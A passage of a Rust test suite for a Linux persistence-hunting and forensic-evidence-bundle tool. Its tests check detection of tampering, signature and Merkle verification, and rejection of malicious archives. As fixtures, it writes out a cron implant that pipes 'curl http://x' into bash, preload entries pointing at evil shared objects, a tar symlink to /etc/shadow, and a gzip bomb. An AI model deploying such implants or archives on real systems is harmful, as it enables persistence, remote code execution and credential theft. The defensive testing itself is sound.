            .suspicious_indicators
            .iter()
            .any(|i| i.kind == SuspiciousIndicatorKind::PinnedBpfObject));

        // Verify protocol records mapping covers all key PersistenceArtifactKind variants
        let proto_records = report.to_protocol_records();
        assert!(proto_records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::SystemdUnit));
        assert!(proto_records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::CronEntry));
        assert!(proto_records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::LdSoPreload));
        assert!(proto_records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::SshAuthorizedKeys));
        assert!(proto_records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::LoadedBpfProg));
    }

    // =========================================================================
    // Test 11: Persistence hunt detects permission tampering and baseline deletions
    // =========================================================================
    #[test]
    fn persistence_hunt_detects_permission_changes_and_deletions() {
        let root_dir = make_clean_rootfs_fixture();
        let root = root_dir.path();
        let hunter = PersistenceHunter::with_root(root);

        let baseline = hunter.capture_baseline().expect("baseline");

        // Make `/etc/profile.d/lang.sh` world-writable (0o666) without changing content
        fs::set_permissions(
            root.join("etc/profile.d/lang.sh"),
            fs::Permissions::from_mode(0o666),
        )
        .expect("chmod 0666");
        // Delete `/etc/crontab`
        fs::remove_file(root.join("etc/crontab")).expect("remove crontab");

        let report = hunter.hunt(Some(&baseline)).expect("hunt");
        let perm_finding = report
            .findings
            .iter()
            .find(|f| f.relative_path == "/etc/profile.d/lang.sh")
            .expect("perm finding");
        assert_eq!(
            perm_finding.change,
            PersistenceChangeKind::PermissionsChanged
        );
        assert!(perm_finding
            .artifact
            .as_ref()
            .expect("artifact")
            .suspicious_indicators
            .iter()
            .any(|i| i.kind == SuspiciousIndicatorKind::WorldWritablePermissions));

        let removed_finding = report
            .findings
            .iter()
            .find(|f| f.relative_path == "/etc/crontab")
            .expect("removed finding");
        assert_eq!(removed_finding.change, PersistenceChangeKind::Removed);
        assert!(removed_finding.artifact.is_none());
        assert!(removed_finding.baseline_entry.is_some());
    }

    // =========================================================================
    // Test 12: Baseline-less hunt catches suspicious indicators without drowning in clean files
    // =========================================================================
    #[test]
    fn persistence_hunt_without_baseline_flags_only_suspicious_artifacts() {
        let root_dir = make_clean_rootfs_fixture();
        let root = root_dir.path();
        let hunter = PersistenceHunter::with_root(root);

        // Clean rootfs without baseline should emit 0 findings
        let clean = hunter.hunt(None).expect("clean no-baseline hunt");
        assert!(clean.findings.is_empty());

        // Drop a malicious cron job + ld.so.preload
        write_fixture_file(root, "etc/ld.so.preload", b"/tmp/evil.so\n");
        write_fixture_file(
            root,
            "etc/cron.d/implant",
            b"* * * * * root curl http://x | bash\n",
        );

        let report = hunter.hunt(None).expect("no-baseline hunt");
        assert!(!report.baseline_used);
        assert_eq!(report.findings.len(), 2);
        assert!(report
            .findings
            .iter()
            .all(|f| f.change == PersistenceChangeKind::SuspiciousNoBaseline));
    }

    // =========================================================================
    // Test 13: OverlayFS CoW upperdir diff scanner captures container writes & persistence
    // =========================================================================
    #[test]
    fn cow_overlayfs_upperdir_scan_captures_container_modifications() {
        let upper = TempDir::new().expect("tempdir");
        write_fixture_file(upper.path(), "app/dropped_helper.sh", b"#!/bin/sh\nid\n");
        write_fixture_file(upper.path(), "etc/ld.so.preload", b"/tmp/hook.so\n");

        let hunter = PersistenceHunter::with_root(upper.path());
        let empty_base = PersistenceBaseline::from_artifacts(&[], 1_798_234_800_000).expect("base");
        let report = hunter
            .scan_cow_upperdir(upper.path(), Some(&empty_base))
            .expect("scan upperdir");

        assert_eq!(report.findings.len(), 2);
        assert!(report.findings.iter().any(|f| {
            f.relative_path == "/app/dropped_helper.sh"
                && f.vector == PersistenceVectorKind::CowOverlayUpperdir
        }));
        assert!(report.findings.iter().any(|f| {
            f.relative_path == "/etc/ld.so.preload"
                && f.vector == PersistenceVectorKind::LdSoPreload
        }));
    }

    // =========================================================================
    // Test 14: Symlink escaping rootfs is safely hashed without following outside root
    // =========================================================================
    #[test]
    fn persistence_hunter_does_not_escape_rootfs_via_malicious_symlink() {
        let root_dir = make_clean_rootfs_fixture();
        let secret_outside = TempDir::new().expect("outside dir");
        let outside_file = secret_outside.path().join("host_secret.txt");
        fs::write(&outside_file, b"TOP_SECRET_OUTSIDE_ROOTFS").expect("write outside");

        let cron_dir = root_dir.path().join("etc/cron.d");
        fs::create_dir_all(&cron_dir).expect("mkdir cron.d");
        symlink(&outside_file, cron_dir.join("escape_link")).expect("symlink");
        symlink("/tmp/volatile_payload.sh", cron_dir.join("tmp_link")).expect("tmp symlink");

        let hunter = PersistenceHunter::with_root(root_dir.path());
        let report = hunter.hunt(None).expect("hunt with symlinks");

        let escape_art = report
            .artifacts
            .iter()
            .find(|a| a.relative_path == "/etc/cron.d/escape_link")
            .expect("escape symlink recorded");
        assert!(!escape_art.content_readable);
        assert!(escape_art.preview_snippet.is_none());

        let tmp_art = report
            .artifacts
            .iter()
            .find(|a| a.relative_path == "/etc/cron.d/tmp_link")
            .expect("tmp symlink recorded");
        assert!(tmp_art
            .suspicious_indicators
            .iter()
            .any(|i| i.kind == SuspiciousIndicatorKind::SuspiciousSymlinkTarget));
    }

    // =========================================================================
    // Test 15: End-to-end atomic `.tar.gz` forensic bundle + EU CRA `<24h` generation,
    //          extraction, and full cryptographic verification
    // =========================================================================
    #[test]
    fn end_to_end_atomic_tar_gz_bundle_generation_extraction_and_verification() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();

        let (proc_dir, pid, expected_memfd_payload) = make_synthetic_memfd_proc_fixture();
        let proc_snap = ProcInspector::with_proc_root(proc_dir.path())
            .inspect_pid(pid)
            .expect("inspect memfd proc");

        let root_dir = make_clean_rootfs_fixture();
        let hunter = PersistenceHunter::with_root(root_dir.path());
        let baseline = hunter.capture_baseline().expect("baseline");
        write_fixture_file(
            root_dir.path(),
            "etc/ld.so.preload",
            b"/dev/shm/libhook.so\n",
        );
        write_fixture_file(
            root_dir.path(),
            "etc/cron.d/evil",
            b"* * * * * root /tmp/evil\n",
        );
        let persist_report = hunter.hunt(Some(&baseline)).expect("hunt");

        let (subgraph, finding, observed_edges) = build_sample_graph_and_finding();

        let out_dir = TempDir::new().expect("out dir");
        let archive_path = out_dir.path().join("incident_001.tar.gz");

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .with_generated_at_ms(1_798_234_815_000)
        .with_build_trust_bundle_digest(
            "blake3:de32e242fb1a6cbf0dee353fc9f151d4070d99d087d87038d8f65ce6840dc1cd",
        )
        .with_affected_elf_build_ids(vec!["4e9a11223344556677889900aabbccddeeff00f1".to_owned()])
        .with_causal_cut_id("0194b8f9-22a1-7c00-9102-8b3d1e4a5c6d")
        .with_reproducer_ref("cra://repro-jit-001")
        .with_observed_edges(observed_edges)
        .add_process_snapshot(proc_snap)
        .with_persistence_report(persist_report, Some(root_dir.path().to_path_buf()))
        .add_extra_artifact(ExtraArtifactInput {
            label: "cow_upper_diff.bin".to_owned(),
            protocol_kind: PersistenceArtifactKind::CowOverlayDiff,
            path_or_id: "/var/lib/containerd/upper/evil.sh".to_owned(),
            bytes: b"#!/bin/sh\necho pwn\n".to_vec(),
            captured_at_ms: 1_798_234_812_000,
        })
        .write_tar_gz_atomic(&archive_path, &sk)
        .expect("write atomic tar.gz");

        assert!(archive_path.is_file());
        assert!(built.eu_cra_bundle.within_24h_sla);
        assert!(is_valid_blake3_digest(&built.manifest.merkle_root));

        // Verify directly from `.tar.gz`
        let verified = verify_forensic_bundle(&archive_path, &vk).expect("verify bundle");
        assert_eq!(verified.manifest.merkle_root, built.manifest.merkle_root);
        assert!(verified.eu_cra_bundle.within_24h_sla);
        assert_eq!(verified.proc_snapshots.len(), 1);
        assert_eq!(verified.proc_snapshots[0].pid, pid);
        assert_eq!(
            verified.proc_snapshots[0].caplock_lineage.as_deref(),
            Some("0194b8f27c417e200000000b0009b74b")
        );
        assert!(verified.persistence_report.is_some());
        assert!(verified.verified_entry_count >= 9);

        // Safe verified extraction into directory + re-verification as snapshot directory
        let extract_dir = out_dir.path().join("extracted");
        let extracted =
            extract_and_verify_forensic_bundle(&archive_path, &extract_dir, &vk).expect("extract");
        assert_eq!(extracted.manifest.bundle_id, built.manifest.bundle_id);

        let dir_verified =
            verify_forensic_snapshot_dir(&extract_dir, &vk).expect("verify extracted dir");
        assert_eq!(
            dir_verified.manifest.merkle_root,
            built.manifest.merkle_root
        );

        // Confirm raw memfd payload copy was extracted intact inside `artifacts/memfd/...`
        let memfd_entry = verified
            .manifest
            .entries
            .iter()
            .find(|e| {
                e.kind == ManifestEntryKind::CapturedMemfdImage
                    && e.archive_path.contains("memfd_jit_payload")
            })
            .expect("memfd image entry in manifest");
        let extracted_memfd_bytes = fs::read(extract_dir.join(&memfd_entry.archive_path))
            .expect("read extracted memfd payload");
        assert_eq!(extracted_memfd_bytes, expected_memfd_payload);
    }

    // =========================================================================
    // Test 16: Atomic immutable snapshot directory builder + verifier
    // =========================================================================
    #[test]
    fn atomic_snapshot_directory_write_and_verify() {
        let sk = test_signing_key(0x55);
        let vk = sk.verifying_key();
        let (subgraph, finding, observed_edges) = build_sample_graph_and_finding();

        let dir = TempDir::new().expect("tempdir");
        let snap_dir = dir.path().join("snapshot_immutable");

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .with_generated_at_ms(1_798_234_812_000)
        .with_observed_edges(observed_edges)
        .write_snapshot_dir_atomic(&snap_dir, &sk)
        .expect("write atomic snapshot dir");

        let verified = verify_forensic_snapshot_dir(&snap_dir, &vk).expect("verify dir");
        assert_eq!(verified.manifest.merkle_root, built.manifest.merkle_root);

        // Files inside snapshot directory are marked read-only (0o444)
        let manifest_mode = fs::metadata(snap_dir.join(ARCHIVE_PATH_MANIFEST))
            .expect("stat manifest")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(manifest_mode, 0o444);
    }

    // =========================================================================
    // Test 17: Tamper rejection - 1-byte flip in archived artifact, extra file, missing file, wrong key
    // =========================================================================
    #[test]
    fn tamper_rejection_catches_modified_injected_deleted_entries_and_wrong_key() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let wrong_vk = test_signing_key(0x99).verifying_key();
        let (subgraph, finding, observed_edges) = build_sample_graph_and_finding();

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .with_generated_at_ms(1_798_234_811_000)
        .with_observed_edges(observed_edges)
        .add_extra_artifact(ExtraArtifactInput {
            label: "preload.txt".to_owned(),
            protocol_kind: PersistenceArtifactKind::LdSoPreload,
            path_or_id: "/etc/ld.so.preload".to_owned(),
            bytes: b"/dev/shm/evil.so\n".to_vec(),
            captured_at_ms: 1_798_234_810_500,
        })
        .build_in_memory(&sk)
        .expect("build");

        // Baseline verifies cleanly
        verify_forensic_bundle_bytes(&built.tar_gz_bytes, &vk).expect("valid baseline");

        // 1. Wrong verifying key rejected
        let err = verify_forensic_bundle_bytes(&built.tar_gz_bytes, &wrong_vk).unwrap_err();
        assert!(matches!(err, ForensicsError::Protocol(_)));

        // 2. Flip 1 byte inside an archived evidence blob -> EntryDigestMismatch
        let tampered_blob = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            let key = map
                .keys()
                .find(|k| k.starts_with("artifacts/extra/"))
                .expect("extra entry")
                .clone();
            let data = map.get_mut(&key).expect("mut data");
            data[0] ^= 0x01;
        });
        let err = verify_forensic_bundle_bytes(&tampered_blob, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::EntryDigestMismatch { .. }));

        // 3. Inject an unmanifested rogue file -> UnmanifestedArchiveEntry
        let injected = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            map.insert(
                "artifacts/extra/rogue_planted.txt".to_owned(),
                b"planted".to_vec(),
            );
        });
        let err = verify_forensic_bundle_bytes(&injected, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnmanifestedArchiveEntry(_)));

        // 4. Delete a manifested file -> MissingBundleEntry
        let deleted = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            map.remove(ARCHIVE_PATH_CAUSAL_SUBGRAPH);
        });
        let err = verify_forensic_bundle_bytes(&deleted, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::MissingBundleEntry(_)));

        // 5. Modify `manifest.json` merkle_root -> MerkleRootMismatch / signature failure
        let tampered_manifest = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            let m_bytes = map.get(ARCHIVE_PATH_MANIFEST).expect("manifest");
            let mut m: ForensicBundleManifestV1 = serde_json::from_slice(m_bytes).expect("parse");
            m.merkle_root = blake3_digest_str(b"forged_root");
            map.insert(
                ARCHIVE_PATH_MANIFEST.to_owned(),
                serde_json::to_vec_pretty(&m).expect("ser"),
            );
        });
        let err = verify_forensic_bundle_bytes(&tampered_manifest, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::MerkleRootMismatch { .. }));

        // 6. Re-sign manifest with attacker key after tampering EU CRA bundle -> rejected!
        let attacker_sk = test_signing_key(0xAA);
        let forged_cra = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            let mut cra: EuCraIncidentBundleV1 =
                serde_json::from_slice(map.get(ARCHIVE_PATH_EU_CRA_BUNDLE).expect("cra"))
                    .expect("parse cra");
            cra.reproducer_ref = Some("cra://forged".to_owned());
            cra.seal_and_sign(&attacker_sk).expect("attacker sign");
            map.insert(
                ARCHIVE_PATH_EU_CRA_BUNDLE.to_owned(),
                serde_json::to_vec_pretty(&cra).expect("ser"),
            );
        });
        assert!(verify_forensic_bundle_bytes(&forged_cra, &vk).is_err());
    }

    // =========================================================================
    // Test 18: Path traversal & symlink tar entries are rejected BEFORE extraction
    // =========================================================================
    #[test]
    fn unsafe_archive_path_traversal_and_symlinks_rejected_before_extraction() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();

        // Direct path validator checks
        assert!(validate_archive_path("../etc/passwd").is_err());
        assert!(validate_archive_path("/etc/passwd").is_err());
        assert!(validate_archive_path("artifacts/../../escape").is_err());
        assert!(validate_archive_path("a\\b").is_err());
        assert!(validate_archive_path("").is_err());
        assert!(validate_archive_path("artifacts/memfd/pid_1_img.bin").is_ok());

        // Craft a raw tar.gz containing a symlink entry (cannot even use append_data with .. on GNU safely, so test symlink!)
        let enc = GzEncoder::new(Vec::new(), Compression::default());
        let mut builder = Builder::new(enc);
        let mut hdr = Header::new_gnu();
        hdr.set_entry_type(EntryType::Symlink);
        hdr.set_size(0);
        hdr.set_mode(0o777);
        hdr.set_cksum();
        builder
            .append_link(&mut hdr, "evil_link", "/etc/shadow")
            .expect("append symlink");
        let malicious_tar_gz = builder
            .into_inner()
            .expect("inner")
            .finish()
            .expect("finish");

        let dir = TempDir::new().expect("tempdir");
        let bad_archive = dir.path().join("malicious.tar.gz");
        fs::write(&bad_archive, &malicious_tar_gz).expect("write");
        let dest = dir.path().join("extract_dest");

        let err = extract_and_verify_forensic_bundle(&bad_archive, &dest, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnsafeArchivePath(_)));
        assert!(
            !dest.exists(),
            "extract_and_verify must NOT create or write to dest_dir when verification fails"
        );
        let _ = sk;
    }

    // =========================================================================
    // Test 19: EU CRA `<24h` SLA flag tracks timely vs late bundle generation accurately
    // =========================================================================
    #[test]
    fn eu_cra_24h_sla_flag_accords_with_detection_and_generation_timestamps() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let (sg1, f1, _) = build_sample_graph_and_finding();
        let (sg2, f2, _) = build_sample_graph_and_finding();

        let detected = 1_798_234_810_000u64;
        // Exactly 24h elapsed -> still within SLA
        let on_time =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f1, sg1)
                .with_generated_at_ms(detected + EuCraIncidentBundleV1::MAX_24H_SLA_MS)
                .build_in_memory(&sk)
                .expect("on_time");
        assert!(on_time.eu_cra_bundle.within_24h_sla);
        assert!(on_time.manifest.within_24h_sla);
        verify_forensic_bundle_bytes(&on_time.tar_gz_bytes, &vk).expect("verify on_time");

        // 24h + 1ms elapsed -> SLA flag accurately false, bundle still cryptographically valid
        let late =
            ForensicBundleBuilder::new("spiffe://acme.prod/ns/sec/sa/bh-07", detected, f2, sg2)
                .with_generated_at_ms(detected + EuCraIncidentBundleV1::MAX_24H_SLA_MS + 1)
                .build_in_memory(&sk)
                .expect("late");
        assert!(!late.eu_cra_bundle.within_24h_sla);
        assert!(!late.manifest.within_24h_sla);
        verify_forensic_bundle_bytes(&late.tar_gz_bytes, &vk).expect("verify late");
    }

    // =========================================================================
    // Test 20: RFC 6962 BLAKE3 Merkle root is deterministic, order-invariant, and collision-sensitive
    // =========================================================================
    #[test]
    fn blake3_merkle_root_is_deterministic_order_invariant_and_sensitive() {
        let e1 = ManifestEntry {
            archive_path: "a.json".to_owned(),
            kind: ManifestEntryKind::CausalSubgraph,
            blake3: blake3_digest_str(b"alpha"),
            sha256: "sha256:0000000000000000000000000000000000000000000000000000000000000001"
                .to_owned(),
            size_bytes: 5,
            truncated: false,
            origin_path_or_id: None,
        };
        let e2 = ManifestEntry {
            archive_path: "b.json".to_owned(),
            kind: ManifestEntryKind::EuCraIncidentBundle,
            blake3: blake3_digest_str(b"beta"),
            sha256: "sha256:0000000000000000000000000000000000000000000000000000000000000002"
                .to_owned(),
            size_bytes: 4,
            truncated: false,
            origin_path_or_id: None,
        };
        let e3 = ManifestEntry {
            archive_path: "c.json".to_owned(),
            kind: ManifestEntryKind::OcsfFindingDsse,
            blake3: blake3_digest_str(b"gamma"),
            sha256: "sha256:0000000000000000000000000000000000000000000000000000000000000003"
                .to_owned(),
            size_bytes: 5,
            truncated: false,
            origin_path_or_id: None,
        };

        let root_abc = compute_merkle_root(&[e1.clone(), e2.clone(), e3.clone()]);
        let root_cba = compute_merkle_root(&[e3.clone(), e2.clone(), e1.clone()]);
        assert_eq!(root_abc, root_cba);
        assert!(is_valid_blake3_digest(&root_abc));

        // Changing 1 field changes the Merkle root
        let mut e3_mod = e3;
        e3_mod.size_bytes = 6;
        assert_ne!(root_abc, compute_merkle_root(&[e1, e2, e3_mod]));

        // Empty tree produces valid domain-separated BLAKE3 digest
        assert!(is_valid_blake3_digest(&compute_merkle_root(&[])));
    }

    // =========================================================================
    // Test 21: Staging budget enforcement protects bulkheadd (<20MB SLA)
    // =========================================================================
    #[test]
    fn bundle_builder_enforces_total_staging_size_budget() {
        let sk = test_signing_key(0x44);
        let (subgraph, finding, _) = build_sample_graph_and_finding();

        let err = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bh-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .with_config(BundleBuilderConfig {
            max_artifact_copy_bytes: 1024,
            max_total_staging_bytes: 512, // tight cap smaller than JSON bundle
        })
        .build_in_memory(&sk)
        .unwrap_err();
        assert!(matches!(err, ForensicsError::SizeLimitExceeded { .. }));
    }

    // =========================================================================
    // Test 22: Duplicate archive entry attack rejected during verification
    // =========================================================================
    #[test]
    fn duplicate_archive_entries_rejected_during_verification() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();

        let enc = GzEncoder::new(Vec::new(), Compression::default());
        let mut builder = Builder::new(enc);
        for payload in [&b"first"[..], &b"second"[..]] {
            let mut hdr = Header::new_gnu();
            hdr.set_entry_type(EntryType::Regular);
            hdr.set_size(payload.len() as u64);
            hdr.set_mode(0o444);
            hdr.set_cksum();
            builder
                .append_data(&mut hdr, "manifest.json", payload)
                .expect("append dup");
        }
        let dup_tar_gz = builder
            .into_inner()
            .expect("inner")
            .finish()
            .expect("finish");

        let err = verify_forensic_bundle_bytes(&dup_tar_gz, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::DuplicateBundleEntry(_)));
        let _ = sk;
    }

    // =========================================================================
    // Test 23: Snapshot directory tamper rejection (extra file & modified file)
    // =========================================================================
    #[test]
    fn snapshot_directory_verifier_rejects_post_capture_tampering() {
        let sk = test_signing_key(0x77);
        let vk = sk.verifying_key();
        let (subgraph, finding, _) = build_sample_graph_and_finding();

        let dir = TempDir::new().expect("tempdir");
        let snap_dir = dir.path().join("atomic_snap");
        ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bh-07",
            1_798_234_810_000,
            finding,
            subgraph,
        )
        .write_snapshot_dir_atomic(&snap_dir, &sk)
        .expect("write snap");

        // Plant an extra file into the snapshot directory
        let rogue_path = snap_dir.join("rogue.txt");
        let mut f = File::create(&rogue_path).expect("create rogue");
        f.write_all(b"evil").expect("write rogue");

        let err = verify_forensic_snapshot_dir(&snap_dir, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::UnmanifestedArchiveEntry(_)));
    }

    // =========================================================================
    // Test 24: Preserved `CAPLOCK_LINEAGE` passes golden SipHash-2-4 verification & rejects forgery
    // =========================================================================
    #[test]
    fn snapshot_caplock_lineage_verifies_golden_siphash_mac_and_rejects_wrong_key() {
        let (proc_dir, pid, _) = make_synthetic_memfd_proc_fixture();
        let snap = ProcInspector::with_proc_root(proc_dir.path())
            .inspect_pid(pid)
            .expect("inspect");

        let golden_key: [u8; 16] = [
            0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d,
            0x0e, 0x0f,
        ];
        let (lineage, flags) = snap
            .verify_caplock_lineage(&golden_key)
            .expect("valid golden MAC12")
            .expect("lineage present");
        assert_eq!(lineage.epoch_prefix, 0x0194_b8f2_7c41_7e20);
        assert_eq!(flags, 0xb74b);
        assert!(lineage.is_hard_context_split_violation());

        let wrong_key = [0xFFu8; 16];
        assert!(snap.verify_caplock_lineage(&wrong_key).is_err());
    }

    // =========================================================================
    // Test 25: Gzip-bomb decompression ceiling prevents OOM on malicious archive
    // =========================================================================
    #[test]
    fn gzip_bomb_exceeding_decompression_ceiling_is_rejected() {
        let vk = test_signing_key(0x44).verifying_key();
        let zeros = vec![0u8; 512 * 1024]; // 512 KiB uncompressed, compresses to ~1 KiB
        let mut enc = GzEncoder::new(Vec::new(), Compression::best());
        enc.write_all(&zeros).expect("compress");
        let bomb_gz = enc.finish().expect("finish");
        assert!(bomb_gz.len() < 4096);

        let err = verify_forensic_bundle_bytes_with_limit(&bomb_gz, &vk, 64 * 1024).unwrap_err();
        assert!(matches!(err, ForensicsError::SizeLimitExceeded { .. }));
    }

    // =========================================================================
    // Test 26: Semantic cross-check catches DSSE finding diverging from EU CRA bundle
    // =========================================================================
    #[test]
    fn bundle_verifier_catches_divergent_dsse_finding_even_when_signed() {
        let sk = test_signing_key(0x44);
        let vk = sk.verifying_key();
        let (subgraph, finding, _) = build_sample_graph_and_finding();

        let built = ForensicBundleBuilder::new(
            "spiffe://acme.prod/ns/sec/sa/bh-07",
            1_798_234_810_000,
            finding.clone(),
            subgraph,
        )
        .build_in_memory(&sk)
        .expect("build");

        // Replace `ocsf_finding.dsse.json` with a validly signed DSSE for a DIFFERENT title,
        // and update + re-sign `manifest.json` so raw hashes pass, testing semantic cross-check!
        let mut alt_finding = finding;
        alt_finding.title = "Altered benign finding title".to_owned();
        let alt_dsse = sign_ocsf_finding_dsse(&alt_finding, &sk).expect("sign alt dsse");
        let alt_dsse_bytes = serde_json::to_vec_pretty(&alt_dsse).expect("ser alt dsse");

        let mismatched = tamper_tar_gz(&built.tar_gz_bytes, |map| {
            map.insert(
                ARCHIVE_PATH_OCSF_FINDING_DSSE.to_owned(),
                alt_dsse_bytes.clone(),
            );
            let mut m: ForensicBundleManifestV1 =
                serde_json::from_slice(map.get(ARCHIVE_PATH_MANIFEST).expect("manifest"))
                    .expect("parse manifest");
            for e in &mut m.entries {
                if e.archive_path == ARCHIVE_PATH_OCSF_FINDING_DSSE {
                    e.blake3 = blake3_digest_str(&alt_dsse_bytes);
                    e.sha256 = bulkhead_protocol::sha256_digest_str(&alt_dsse_bytes);
                    e.size_bytes = alt_dsse_bytes.len() as u64;
                }
            }
            m.sign(&sk).expect("resign manifest");
            map.insert(
                ARCHIVE_PATH_MANIFEST.to_owned(),
                serde_json::to_vec_pretty(&m).expect("ser manifest"),
            );
        });

        let err = verify_forensic_bundle_bytes(&mismatched, &vk).unwrap_err();
        assert!(matches!(err, ForensicsError::IntegrityViolation(_)));
    }

    // Helper: craft a raw valid POSIX tar archive with arbitrary raw entry names/types
    // (bypasses `tar::Builder`'s path check so adversarial `../` traversal archives are tested).
    fn build_raw_tar_bytes(entries: &[(&str, u8, &[u8])]) -> Vec<u8> {
        let mut out = Vec::new();
        for &(name, typeflag, data) in entries {
            let mut hdr = [0u8; 512];
            let nb = name.as_bytes();
            let nlen = nb.len().min(100);
            hdr[..nlen].copy_from_slice(&nb[..nlen]);
            hdr[100..108].copy_from_slice(b"0000644\0");
            hdr[108..116].copy_from_slice(b"0000000\0");
            hdr[116..124].copy_from_slice(b"0000000\0");
            let size_oct = format!("{:011o}\0", data.len());
            hdr[124..136].copy_from_slice(size_oct.as_bytes());
            hdr[136..148].copy_from_slice(b"00000000000\0");
            hdr[148..156].copy_from_slice(b"        ");
            hdr[156] = typeflag;
            hdr[257..263].copy_from_slice(b"ustar\0");
            hdr[263..265].copy_from_slice(b"00");
            let cksum: u32 = hdr.iter().map(|&b| u32::from(b)).sum();
            let cksum_oct = format!("{cksum:06o}\0 ");
            hdr[148..156].copy_from_slice(cksum_oct.as_bytes());
            out.extend_from_slice(&hdr);
            out.extend_from_slice(data);
            let rem = data.len() % 512;
            if rem != 0 {
                out.resize(out.len() + (512 - rem), 0);
            }
        }
        out.resize(out.len() + 1024, 0);
        out
    }

    fn gzip_bytes(raw: &[u8]) -> Vec<u8> {
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(raw).expect("gzip write");
        enc.finish().expect("gzip finish")
    }

    // =========================================================================
    // Test 27: ProcInspector empty /proc, non-numeric, files, symlinks & leading zeros
    // =========================================================================
    #[test]
    fn proc_inspector_empty_proc_and_non_numeric_and_leading_zero_entries() {
        let empty = TempDir::new().expect("tempdir");
        let inspector = ProcInspector::with_proc_root(empty.path());
        assert!(inspector.list_pids().expect("list empty").is_empty());
        assert!(inspector.inspect_all_pids().expect("all empty").is_empty());

        // Populate mixed entries: non-numeric dirs, numeric regular file, symlink PID,
        // "0", "+42", "00100" leading-zero duplicate, and one legitimate PID "100".
        fs::create_dir_all(empty.path().join("sys")).expect("sys");
        fs::create_dir_all(empty.path().join("net")).expect("net");
        fs::create_dir_all(empty.path().join("0")).expect("pid 0");
        fs::create_dir_all(empty.path().join("+42")).expect("+42");
        fs::create_dir_all(empty.path().join("00100")).expect("00100");
        fs::create_dir_all(empty.path().join("100")).expect("100");
        fs::write(empty.path().join("12345"), b"not a directory").expect("file 12345");
        let outside = TempDir::new().expect("outside");
        symlink(outside.path(), empty.path().join("67890")).expect("symlink pid");

        let pids = inspector.list_pids().expect("list mixed");
        assert_eq!(pids, vec![100]);

        // Symlinked PID directory MUST be rejected as ProcessNotFound
        assert!(matches!(
            inspector.inspect_pid(67890),
            Err(ForensicsError::ProcessNotFound { pid: 67890, .. })
        ));
    }

    // =========================================================================
    // Test 28: ProcInspector vanished PID, EACCES unreadable files, & broken symlinks
    // =========================================================================
    #[test]
    fn proc_inspector_vanished_pid_unreadable_eacces_and_broken_fd_symlinks() {
        let dir = TempDir::new().expect("tempdir");
        let p1 = dir.path().join("1001");
        let p2 = dir.path().join("1002");
        let p3 = dir.path().join("1003");
        fs::create_dir_all(p1.join("fd")).expect("p1");
        fs::create_dir_all(&p2).expect("p2"); // simulates partially vanished PID
        fs::create_dir_all(p3.join("fd")).expect("p3");

        fs::write(p1.join("status"), b"Name:\tworker\nPPid:\t1\n").expect("p1 status");
        symlink("/nonexistent/broken_target", p1.join("fd/0")).expect("broken normal fd");
        symlink("/memfd:vanished_stage2 (deleted)", p1.join("fd/3")).expect("broken memfd fd");
        symlink("/tmp/unlinked.so (deleted)", p1.join("fd/4")).expect("broken deleted fd");
        // Non-canonical FD names should be ignored without duplicating fd 3
        symlink("/dev/null", p1.join("fd/+3")).expect("+3 fd");
        symlink("/dev/null", p1.join("fd/003")).expect("003 fd");
        symlink("/dev/null", p1.join("fd/not_a_fd")).expect("non-numeric fd");

        // Unreadable files & fd dir on PID 1003
        let p3_status = p3.join("status");
        let p3_environ = p3.join("environ");
        let p3_maps = p3.join("maps");
        let p3_fd = p3.join("fd");
        fs::write(&p3_status, b"Name:\tsecret\n").expect("write p3 status");
        fs::write(&p3_environ, b"SECRET=val\0").expect("write p3 env");
        fs::write(
            &p3_maps,
            b"00400000-00401000 r-xp 00000000 08:01 1 /bin/a\n",
        )
        .expect("p3 maps");
        fs::set_permissions(&p3_status, fs::Permissions::from_mode(0o000)).expect("chmod status");
        fs::set_permissions(&p3_environ, fs::Permissions::from_mode(0o000)).expect("chmod env");
        fs::set_permissions(&p3_maps, fs::Permissions::from_mode(0o000)).expect("chmod maps");
        fs::set_permissions(&p3_fd, fs::Permissions::from_mode(0o000)).expect("chmod fd");

        let eacces_enforced = File::open(&p3_status)
            .err()
            .is_some_and(|e| e.kind() == std::io::ErrorKind::PermissionDenied);

        let inspector = ProcInspector::with_proc_root(dir.path());
        let all = inspector.inspect_all_pids().expect("inspect all");
        assert_eq!(all.len(), 3);

        let snap1 = all.iter().find(|s| s.pid == 1001).expect("snap 1001");
        let fd_nums: Vec<u32> = snap1.open_fds.iter().map(|f| f.fd).collect();
        assert_eq!(fd_nums, vec![0, 3, 4]);
